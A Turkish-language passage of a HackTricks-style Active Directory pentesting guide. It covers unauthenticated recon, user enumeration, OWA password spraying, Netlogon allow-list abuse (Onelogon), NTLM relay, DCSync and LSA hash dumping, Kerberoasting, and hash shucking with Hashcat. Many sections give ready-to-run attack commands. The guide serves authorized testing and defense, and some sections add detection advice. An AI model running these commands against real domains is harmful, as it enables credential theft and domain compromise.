# <span class="translation-source-anchor" id="active-directory-methodology"></span>Active Directory Metodolojisi

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Temel genel bakış

**Active Directory** , **ağ yöneticilerinin** bir ağ içindeki **etki alanlarını**, **kullanıcıları** ve **nesneleri** verimli bir şekilde oluşturup yönetmelerini sağlayan temel bir teknolojidir. Ölçeklenebilir olacak şekilde tasarlanmıştır; çok sayıda kullanıcının yönetilebilir **gruplar** ve **alt gruplar** hâlinde düzenlenmesini sağlarken farklı düzeylerdeki **erişim haklarını** denetler.

**Active Directory** yapısı üç temel katmandan oluşur: **etki alanları**, **ağaçlar** ve **ormanlar**. Bir **etki alanı** , ortak bir veritabanını paylaşan **kullanıcılar** veya **cihazlar** gibi nesnelerden oluşan bir koleksiyondur. **Ağaçlar** , ortak bir yapıyla birbirine bağlanan bu etki alanlarının gruplarıdır; **orman** ise birden fazla ağacın koleksiyonunu ifade eder; birbirlerine **güven ilişkileriyle** bağlanarak kurumsal yapının en üst katmanını oluştururlar. Bu düzeylerin her birinde belirli **erişim** ve **iletişim hakları** tanımlanabilir.

**Active Directory** 'deki temel kavramlar şunlardır:

1. **Dizin** – Active Directory nesneleriyle ilgili tüm bilgileri barındırır.
2. **Nesne** – Dizindeki **kullanıcılar**, **gruplar** veya **paylaşılan klasörler** gibi varlıkları ifade eder.
3. **Etki alanı** – Dizin nesneleri için bir kapsayıcı görevi görür. Bir **orman** içinde, her biri kendi nesne koleksiyonunu barındıran birden fazla etki alanı bulunabilir.
4. **Ağaç** – Ortak bir kök etki alanını paylaşan etki alanları grubu.
5. **Orman** – Active Directory'deki kurumsal yapının en üst düzeyidir; aralarında **güven ilişkileri** bulunan birkaç ağaçtan oluşur.

**Active Directory Etki Alanı Hizmetleri (AD DS)** , bir ağ içindeki merkezi yönetim ve iletişim için kritik öneme sahip çeşitli hizmetleri kapsar. Bu hizmetler şunlardır:

1. **Etki Alanı Hizmetleri** – Veri depolamayı merkezileştirir ve **kullanıcılar** ile **etki alanları** arasındaki etkileşimleri yönetir; **kimlik doğrulama** ve **arama** işlevleri de buna dahildir.
2. **Sertifika Hizmetleri** – Güvenli **dijital sertifikaların** oluşturulmasını, dağıtımını ve yönetimini denetler.
3. **Hafif Dizin Hizmetleri** – **LDAP protokolü** aracılığıyla dizin özellikli uygulamaları destekler.
4. **Dizin Federasyon Hizmetleri** – Kullanıcıların tek bir oturumda birden fazla web uygulamasında kimlik doğrulaması yapabilmesi için **çoklu oturum açma** olanağı sunar.
5. **Hak Yönetimi** – Telif hakkıyla korunan materyallerin izinsiz dağıtımını ve kullanımını düzenleyerek korunmalarına yardımcı olur.
6. **DNS Hizmeti** – **Etki alanı adlarının** çözümlenmesi açısından kritik öneme sahiptir.

Daha ayrıntılı bir açıklama için şuraya bakın: [**TechTerms - Active Directory Tanımı**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos Kimlik Doğrulaması**

Bir **AD'ye nasıl saldırılacağını** öğrenmek için **Kerberos kimlik doğrulama sürecini** çok iyi **anlamanız** gerekir.\
[**Nasıl çalıştığını hâlâ bilmiyorsanız bu sayfayı okuyun.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Hızlı Başvuru Kılavuzu

Bir AD'yi numaralandırmak/sömürmek için çalıştırabileceğiniz komutları hızlıca görmek üzere [https://wadcoms.github.io/](https://wadcoms.github.io) adresine göz atabilirsiniz.

> [!WARNING]
> Kerberos iletişimi, istemcinin doğru SPN için bilet alabilmesi amacıyla normalde **tam nitelikli bir etki alanı adı (FQDN) gerektirir** . Bir makineye IP adresiyle erişmek, Kerberos yerine genellikle NTLM'ye geri dönülmesine neden olur.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Active Directory Keşfi (Kimlik bilgisi/oturum yok)

Bir AD ortamına erişiminiz var ancak herhangi bir kimlik bilginiz/oturumunuz yoksa şunları yapabilirsiniz:

- **Ağ sızma testi yapın:**
  - Ağı tarayın, makineleri ve açık bağlantı noktalarını bulun ve **güvenlik açıklarından yararlanmaya** veya onlardan **kimlik bilgilerini çıkarmaya** çalışın (örneğin, [yazıcılar oldukça ilgi çekici hedefler olabilir](ad-information-in-printers.md)).
  - DNS'yi numaralandırmak; etki alanındaki web sunucuları, yazıcılar, paylaşımlar, VPN, medya sunucuları vb. önemli sunucular hakkında bilgi sağlayabilir.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Bunun nasıl yapılacağı hakkında daha fazla bilgi için Genel [**Sızma Testi Metodolojisi**](../../generic-methodologies-and-resources/pentesting-methodology.md)'ne göz atın.
- **SMB hizmetlerinde null ve Guest erişimini kontrol edin** (modern Windows sürümlerinde bu işe yaramaz):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - SMB sunucusunun nasıl numaralandırılacağına dair daha ayrıntılı bir kılavuzu burada bulabilirsiniz:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **LDAP'yi numaralandırın**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - LDAP'nin nasıl numaralandırılacağına dair daha ayrıntılı bir kılavuzu burada bulabilirsiniz (**anonim erişime özellikle dikkat edin**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Ağı zehirleyin**
  - Responder ile hizmetleri taklit ederek [**kimlik bilgileri toplayın**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - [**aktarma saldırısından yararlanarak**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) ana makineye erişin
  - [**evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856) ile sahte UPnP hizmetlerini **ortaya çıkararak** kimlik bilgileri toplayın
- [**Açık Kaynak İstihbaratı (OSINT)**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Etki alanı ortamlarındaki dahili belgelerden, sosyal medyadan ve hizmetlerden (özellikle web hizmetlerinden) ve ayrıca herkese açık kaynaklardan kullanıcı adlarını/adları çıkarın.
  - Şirket çalışanlarının tam adlarını bulursanız farklı AD **kullanıcı adı biçimlerini (**[**burayı okuyun**](https://activedirectorypro.com/active-directory-user-naming-convention/)) deneyebilirsiniz. En yaygın biçimler şunlardır: _AdSoyad_, _Ad.Soyad_, _AdSoy_ (her birinden 3 harf), _Ad.Soy_, _ASoyad_, _A.Soyad_, _SoyadAd_, _Soyad.Ad_, _SoyadA_, _Soyad.A_, 3 _rastgele harf ve 3 rastgele rakam_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Kullanıcı listeleme

- **Anonim SMB/LDAP listelemesi:** [**SMB sızma testleri**](../../network-services-pentesting/pentesting-smb/index.html) ve [**LDAP sızma testleri**](../../network-services-pentesting/pentesting-ldap.md) sayfalarına göz atın.
- **Kerbrute listelemesi**: **Geçersiz bir kullanıcı adı istendiğinde** sunucu, **Kerberos hata** kodu _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_ ile yanıt verir; bu da kullanıcı adının geçersiz olduğunu belirlememizi sağlar. **Geçerli kullanıcı adları** için sunucu ya **AS-REP yanıtında TGT** döndürür ya da _KRB5KDC_ERR_PREAUTH_REQUIRED_ hatasını verir. Bu hata, kullanıcının ön kimlik doğrulaması yapması gerektiğini belirtir.
- **MS-NRPC'ye kimlik doğrulaması yapmadan erişim**: Etki alanı denetleyicilerindeki MS-NRPC (Netlogon) arabirimine auth-level = 1 (Kimlik doğrulaması yok) ile erişme. Bu yöntem, kimlik bilgisi olmadan kullanıcının veya bilgisayarın var olup olmadığını denetlemek için MS-NRPC arabirimine bağlandıktan sonra `DsrGetDcNameEx2` işlevini çağırır. [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) aracı bu tür listeleme işlemlerini gerçekleştirir. Araştırmaya [buradan](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf) ulaşabilirsiniz<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA (Outlook Web Access) sunucusu**

Ağda bu sunuculardan birini bulduysanız, **sunucuya karşı kullanıcı listelemesi** de yapabilirsiniz. Örneğin, [**MailSniper**](https://github.com/dafthack/MailSniper) aracını kullanabilirsiniz:

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Kullanıcı adı listelerini [**bu GitHub deposunda**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) ve şurada ([**istatistiksel olarak olası kullanıcı adları**](https://github.com/insidetrust/statistically-likely-usernames)) bulabilirsiniz.
>
> Ancak, bundan önce yapmış olmanız gereken keşif aşamasında şirkette çalışan kişilerin **adlarını** öğrenmiş olmalısınız. Ad ve soyadları kullanarak olası geçerli kullanıcı adları oluşturmak için [**namemash.py**](https://gist.github.com/superkojiman/11076951) betiğini kullanabilirsiniz.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Netlogon'da güvenlik açığı bulunan kanallara yönelik izin listesinin kötüye kullanılması (Onelogon)

DC'de **Zerologon** yaması uygulanmış olsa bile, açıkça izin listesine eklenmiş hesaplar **eski/güvenlik açığı bulunan Netlogon güvenli kanal davranışına** hâlâ maruz kalabilir. Riskli yapılandırma, GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** veya buna karşılık gelen kayıt defteri değeridir: **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Bu değer bir **SDDL güvenlik tanımlayıcısıdır** (bkz. [Güvenlik Tanımlayıcıları](security-descriptors.md)). DACL'de ilgili ACE'ye sahip olan herhangi bir hesap veya grup hedef alınabilir. Örneğin, `O:BAG:BAD:(A;;RC;;;WD)` ifadesi **Herkes** için etkili biçimde izin verir.

Uygulamada izlenecek iş akışı:

1. Hem **SYSVOL/GPO** hem de **etkin DC kayıt defterini** kontrol ederek **izin listesinde bulunan sorumluları belirleyin** .
2. SDDL'de bulunan SID'leri gerçek AD kullanıcılarına/bilgisayarlarına **çözümleyin** ve **DC makine hesaplarına**, **güven hesaplarına** ve diğer ayrıcalıklı makinelere öncelik verin.
3. İzin listesinde bulunan hesapla **MS-NRPC / Netlogon kimlik doğrulamasını** tekrar tekrar deneyin.
4. Tahmin başarılı olduktan sonra, hedef hesabın parolasını sıfırlamak için **Netlogon parola belirleme** özelliğini kötüye kullanın (herkese açık PoC, parolayı boş bir dizeye ayarlar).<sup>[[9]](#references)[[10]](#references)</sup>

Herkese açık araçtan hızlı ön inceleme / laboratuvar örnekleri:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **Tarayıcı** kullanışlıdır; çünkü etkin izin listesi **SYSVOL'de**, **kayıt defterinde** veya her ikisinde de bulunabilir.
- İstismar yolu önemlidir; çünkü savunmasız bir hesap belirlendikten sonra **Etki Alanı Yöneticisi ayrıcalıkları gerektirmez** .
- `DC$` gibi bir **Etki Alanı Denetleyicisi makine hesabını** ele geçirmek özellikle tehlikelidir; çünkü bu parolanın sıfırlanması, daha geniş kapsamlı **AD'yi ele geçirme** yollarını doğrudan açabilir.
- **Kaba kuvvet uygulanabilirliği** moda bağlıdır: herkese açık araç, ortadan buluşma yaklaşımını, başka bir bilgisayar hesabı mevcutsa **24 bit** kaba kuvveti ve daha yavaş **32 bit** varyantlarını açıklar.

Tespit / güçlendirme notları:

- İzin listesi ilkesini denetleyin ve geçici, açıkça gerekli uyumluluk istisnaları dışındaki her şeyi kaldırın.
- Savunmasız Netlogon bağlantılarının engellendiğini, tespit edildiğini veya ilke tarafından açıkça izin verildiğini yakalamak için DC **Sistem** olaylarını **5827/5828/5829/5830/5831** izleyin.
- Eski bağımlılık kaldırılana kadar `VulnerableChannelAllowList` içindeki hesapları **yüksek riskli** kabul edin.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Bir veya birkaç kullanıcı adını bilmek

Peki, geçerli bir kullanıcı adınız olduğunu ama parolanız olmadığını biliyorsunuz... O zaman şunu deneyin:

- [**ASREPRoast**](asreproast.md): Bir kullanıcıda _DONT_REQ_PREAUTH_ özniteliği **yoksa** , o kullanıcı için parolanın türevinden elde edilen bir anahtarla şifrelenmiş veriler içeren bir **AS_REP iletisi isteyebilirsiniz** .
- [**Parola Püskürtme**](password-spraying.md): Bulduğumuz kullanıcıların her biriyle en **yaygın parolaları** deneyelim; belki bir kullanıcı zayıf bir parola kullanıyordur (parola ilkesini aklınızda bulundurun!).
  - Kullanıcıların posta sunucularına erişmeye çalışmak için **OWA sunucularına parola püskürtme** de yapabileceğinizi unutmayın.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NS Zehirleme

**ağ** üzerindeki bazı protokolleri **zehirleyerek** , kırmak üzere bazı sorgu **karma değerleri** **elde edebilirsiniz** :


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLM Aktarımı

Active Directory numaralandırması; kullanıcı adları, e-posta tanımlayıcıları ve adlandırma kalıpları, aday ana makineler ve kimlik doğrulamaya zorlanabilecek hizmetler sağlar. Uygulanabilir NTLM [**aktarma saldırılarını**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) ve AD ortamına olası giriş yollarını belirlemek için bu bağlamdan yararlanın.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExec çalışma alanı odaklı keşif ve aktarma duruşu kontrolleri

- AD keşif durumunu her çalışma için ayrı tutmak üzere **`nxcdb` çalışma alanlarını** kullanın: `workspace create <name>` her protokol için `~/.nxc/workspaces/<name>` altında SQLite veritabanları oluşturur (smb/mssql/winrm/ldap vb.). Görünümleri `proto smb|mssql|winrm` ile değiştirin ve toplanan gizli bilgileri `creds` ile listeleyin. İşiniz bittiğinde hassas verileri elle temizleyin: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- **`netexec smb <cidr>`** ile hızlı alt ağ keşfi **etki alanını**, **işletim sistemi sürümünü**, **SMB imzalama gereksinimlerini** ve **Null Auth**'ı gösterir. `(signing:False)` gösteren üyeler **aktarmaya karşı savunmasızdır**; DC'ler ise genellikle imzalama gerektirir.
- Hedeflemeyi kolaylaştırmak için NetExec çıktısından doğrudan **/etc/hosts dosyasında ana bilgisayar adları** oluşturun:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- İmzalama nedeniyle **DC'ye SMB aktarımı engellendiğinde** bile **LDAP** güvenlik duruşunu araştırın: `netexec ldap <dc>` `(signing:None)` / zayıf kanal bağlamasını gösterir. SMB imzalaması zorunlu, ancak LDAP imzalaması devre dışı olan bir DC; **SPN'siz RBCD** gibi kötüye kullanımlar için hâlâ uygun bir **LDAP'ye aktarma** hedefidir.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>İstemci tarafındaki yazıcı kimlik bilgisi sızıntıları → etki alanı kimlik bilgilerinin toplu doğrulanması

- Yazıcı/web arayüzleri bazen **maskelenmiş yönetici parolalarını HTML içine gömer**. Kaynağı/geliştirici araçlarını görüntülemek düz metin parolayı açığa çıkarabilir (ör. `<input value="<password>">`); böylece tarama/yazdırma depolarına Temel kimlik doğrulamasıyla erişilebilir.
- Alınan yazdırma işleri, kullanıcı başına parolalar içeren **düz metin işe alım belgeleri** barındırabilir. Test ederken eşleşmeleri koruyun:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>NTLM Kimlik Bilgilerini Ele Geçirme

**Diğer bilgisayarlara veya paylaşımlara** **boş veya konuk kullanıcıyla** **dosya yerleştirebilir** seniz (SCF dosyası gibi), bir şekilde bu dosyalara erişilmesi size karşı bir NTLM kimlik doğrulama isteği t**etikler** ; böylece kırmak için **NTLM sınamasını** **ele geçirebilirsiniz** :


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Hash Shucking ve NT Adayı Saldırıları

**Hash shucking** , elinizdeki her NT hash'ini, anahtar malzemesi doğrudan NT hash'inden türetilen diğer, daha yavaş biçimler için aday parola olarak kullanır. Kerberos RC4 biletlerinde, NetNTLM sınamalarında veya önbelleğe alınmış kimlik bilgilerinde uzun parolaları kaba kuvvetle denemek yerine NT hash'lerini Hashcat'in NT adayı kiplerine verirsiniz; böylece düz metni hiçbir zaman öğrenmeden parola tekrarını doğrularsınız. Bu yöntem özellikle binlerce güncel ve geçmiş NT hash'ini toplayabildiğiniz bir etki alanı ihlalinden sonra etkilidir.<sup>[[5]](#references)</sup>

Shucking'i şu durumlarda kullanın:

- DCSync, SAM/SECURITY dökümleri veya kimlik bilgisi kasalarından elde ettiğiniz NT hash'lerinden oluşan bir derlemeniz var ve başka etki alanlarında/ormanlarda tekrar kullanımını sınamanız gerekiyor.
- RC4 tabanlı Kerberos materyali (`$krb5tgs$23$`, `$krb5asrep$23$`), NetNTLM yanıtları veya DCC/DCC2 blob'ları yakaladınız.
- Uzun ve kırılamaz parolaların tekrar kullanımını hızla kanıtlamak ve Pass-the-Hash ile hemen ilerlemek istiyorsunuz.

Bu teknik, anahtarları NT hash'i olmayan şifreleme türlerinde **işe yaramaz** (ör. Kerberos etype 17/18 AES). Bir etki alanı yalnızca AES kullanımını zorluyorsa normal parola kiplerine dönmeniz gerekir.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>NT hash derlemesi oluşturma

- **DCSync/NTDS** – Mümkün olan en geniş NT hash kümesini (ve önceki değerlerini) almak için geçmiş verileriyle birlikte `secretsdump.py` kullanın:

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Geçmiş girdileri aday havuzunu önemli ölçüde genişletir; çünkü Microsoft hesap başına en fazla 24 önceki hash'i saklayabilir. NTDS sırlarını toplamanın diğer yolları için bkz.:

{{#ref}}
dcsync.md
{{#endref}}

- **Uç nokta önbellek dökümleri** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (veya Mimikatz `lsadump::sam /patch`), yerel SAM/SECURITY verilerini ve önbelleğe alınmış etki alanı oturum açma bilgilerini (DCC/DCC2) çıkarır. Yinelenenleri kaldırıp bu hash'leri aynı `nt_candidates.txt` listesine ekleyin.
- **Üstverileri izleyin** – Her hash'i üreten kullanıcı adını/etki alanını kaydedin (kelime listesi yalnızca onaltılık değerlerden oluşsa bile). Eşleşen hash'ler, Hashcat kazanan adayı yazdırdığında hangi güvenlik sorumlusunun parolayı tekrar kullandığını hemen gösterir.
- Shucking sırasında örtüşme olasılığını en üst düzeye çıkarmak için aynı ormandan veya güvenilir bir ormandan gelen adayları tercih edin.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Hashcat NT adayı modları

| Hash türü                                | Parola modu | NT adayı modu |
| ---------------------------------------- | ------------- | ----------------- |
| Etki alanı önbelleğe alınmış kimlik bilgileri (DCC)          | 1100          | 31500             |
| Etki alanı önbelleğe alınmış kimlik bilgileri 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ ön kimlik doğrulaması      | 7500          | _N/A_             |
| Kerberos 5 etype 23 TGS-REP (Kerberoasting saldırısı) | 13100         | 35300             |
| Kerberos 5 şifreleme türü 23 AS-REP               | 18200         | 35400             |

Notes:

- NT adayı girdileri **ham 32 karakterlik onaltılık NT karmaları olarak kalmalıdır**. Kural motorlarını devre dışı bırakın (`-r` kullanmayın, hibrit modları kullanmayın); çünkü dönüştürme işlemi aday anahtar materyalini bozar.
- Bu modlar özünde daha hızlı değildir; ancak NTLM anahtar alanı (M3 Max'te yaklaşık 30.000 MH/s), Kerberos RC4'ten (yaklaşık 300 MH/s) yaklaşık 100 kat daha hızlıdır. Özenle seçilmiş bir NT listesini test etmek, yavaş biçimde parola alanının tamamını taramaktan çok daha az maliyetlidir.
- Her zaman **Hashcat'in en güncel derlemesini** kullanın (`git clone https://github.com/hashcat/hashcat && make install`); çünkü 31500/31600/35300/35400 modları yakın zamanda yayımlandı.<sup>[[7]](#references)</sup>
- Şu anda AS-REQ ön kimlik doğrulaması için bir NT modu yoktur ve AES etype'ları (19600/19700), anahtarları ham NT karmalarından değil UTF-16LE parolalarından PBKDF2 ile türetildiği için açık parola gerektirir.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Örnek – Kerberoast RC4 (mod 35300)

1. Düşük ayrıcalıklı bir kullanıcıyla hedef SPN için bir RC4 TGS yakalayın (ayrıntılar için Kerberoast sayfasına bakın):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Bileti NT listenizle ayıklayın:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat her NT adayından RC4 anahtarını türetir ve `$krb5tgs$23$...` blob'unu doğrular. Eşleşme, hizmet hesabının mevcut NT karmalarınızdan birini kullandığını doğrular.

3. Hemen PtH ile geçiş yapın:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Gerekirse açık parolayı daha sonra `hashcat -m 1000 <matched_hash> wordlists/` ile isteğe bağlı olarak kurtarabilirsiniz.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Örnek – Önbelleğe alınmış kimlik bilgileri (mod 31600)

1. Ele geçirilmiş bir iş istasyonundan önbelleğe alınmış oturum açma bilgilerini dökün:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. İlgili etki alanı kullanıcısına ait DCC2 satırını `dcc2_highpriv.txt` dosyasına kopyalayıp ayıklayın:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Başarılı bir eşleşme, listenizde zaten bilinen NT karmasını verir ve önbelleğe alınmış kullanıcının parolayı yeniden kullandığını kanıtlar. Bunu doğrudan PtH için kullanın (`nxc smb <dc_ip> -u highpriv -H <hash>`) veya parolanın metin hâlini elde etmek üzere hızlı NTLM modunda kaba kuvvet uygulayın.

Aynı iş akışı NetNTLM sorgulama-yanıtları (`-m 27000/27100`) ve DCC (`-m 31500`) için de geçerlidir. Eşleşmeyi bulduğunuzda aktarma, SMB/WMI/WinRM PtH işlemlerini başlatabilir veya NT karmasını maskeler/kurallarla çevrimdışı olarak yeniden kırmayı deneyebilirsiniz.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Kimlik bilgileri/oturumla Active Directory'yi numaralandırma

Bu aşamada, geçerli bir etki alanı hesabının **kimlik bilgilerini veya oturumunu ele geçirmiş olmanız gerekir.** Geçerli kimlik bilgileriniz veya etki alanı kullanıcısı olarak bir kabuğunuz varsa, **önce verilen seçeneklerin diğer kullanıcıları ele geçirmek için hâlâ kullanılabileceğini unutmayın**.

Kimliği doğrulanmış numaralandırmaya başlamadan önce **Kerberos çift atlama sorununu** anlayın.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Numaralandırma

Bir hesabı ele geçirmek, etki alanını değerlendirmeye yönelik **önemli bir adımdır**, çünkü kimliği doğrulanmış **Active Directory numaralandırmasını** mümkün kılar:

[**ASREPRoast**](asreproast.md) ile ilgili olarak artık savunmasız olabilecek tüm kullanıcıları bulabilir, [**Parola püskürtme**](password-spraying.md) ile ilgili olarak da **tüm kullanıcı adlarının listesini** alabilir ve ele geçirilen hesabın parolasını, boş parolaları ve yeni, umut vadeden parolaları deneyebilirsiniz.

- Temel keşif yapmak için [**CMD'yi kullanabilirsiniz**](../basic-cmd-for-pentesters.md#domain-info)
- Daha gizli bir yöntem olan keşif için [**PowerShell'i de kullanabilirsiniz**](../basic-powershell-for-pentesters/index.html)
- Daha ayrıntılı bilgi çıkarmak için [**powerview'ı da kullanabilirsiniz**](../basic-powershell-for-pentesters/powerview.md)
- Active Directory'de keşif için bir başka harika araç da [**BloodHound**](bloodhound.md)'dur. **Pek gizli değildir** (kullandığınız toplama yöntemlerine bağlı olarak), ancak **bunu önemsemiyorsanız** kesinlikle denemelisiniz. Kullanıcıların nerelere RDP yapabildiğini, diğer gruplara giden yolları vb. bulun.
  - **Diğer otomatik AD numaralandırma araçları:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- İlginç bilgiler içerebilecek [**AD'nin DNS kayıtları**](ad-dns-records.md).
- Dizini numaralandırmak için kullanabileceğiniz **grafik arayüzlü bir araç** , **SysInternal** Suite'teki **AdExplorer.exe** 'dir.
- Kimlik bilgilerini _userPassword_ ve _unixUserPassword_ alanlarında, hatta kullanıcıların _description_ ve _info_ notlarında aramak için LDAP veritabanında **ldapsearch** ile de arama yapabilirsiniz. _info_ alanındaki etiketsiz, parola biçimindeki bir belirteç yalnızca bir adaydır: amacını ve geçerliliğini ayrıca doğrulayın ve rutin numaralandırma çıktısına notların içeriğini eklemeyin. Diğer yöntemler için [PayloadsAllTheThings'teki AD Kullanıcı yorumunda parola](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) sayfasına bakın.
- Yetkilendirme izin verdiğinde `\\<dc>\NETLOGON` veya `\\<dc>\SYSVOL\<domain>\scripts` altındaki **erişebildiğiniz** etki alanı oturum açma ve sürücü eşleme betiklerini inceleyin. Microsoft, NETLOGON paylaşımının betik dizini işlevini [belgeliyor](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller). Önce adları listeleyin, ardından yalnızca ilgili ve okunabilir betikleri boyut sınırı içinde inceleyin; tüm paylaşımı dökmeyin veya rutin numaralandırma sırasında kimlik bilgisi değerlerini ekrana yazdırmayın. PowerShell'deki [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) çağrısı, betikte düz metin olarak saklanan bir parolayı **korumaz** . Çağrının kendisi, bir sırrın koda gömülü olduğunu kanıtlamaz: gerçek girdisini izleyin, ardından hesabı, kimlik bilgisinin geçerliliğini ve ayrıcalıkları ayrıca doğrulayın. Etki alanı betiği, yerel ana makine numaralandırmasından ayrı, uzaktaki paylaşımların incelenmesidir.
- **Linux** kullanıyorsanız, [**pywerview**](https://github.com/the-useless-one/pywerview) ile etki alanını da numaralandırabilirsiniz.
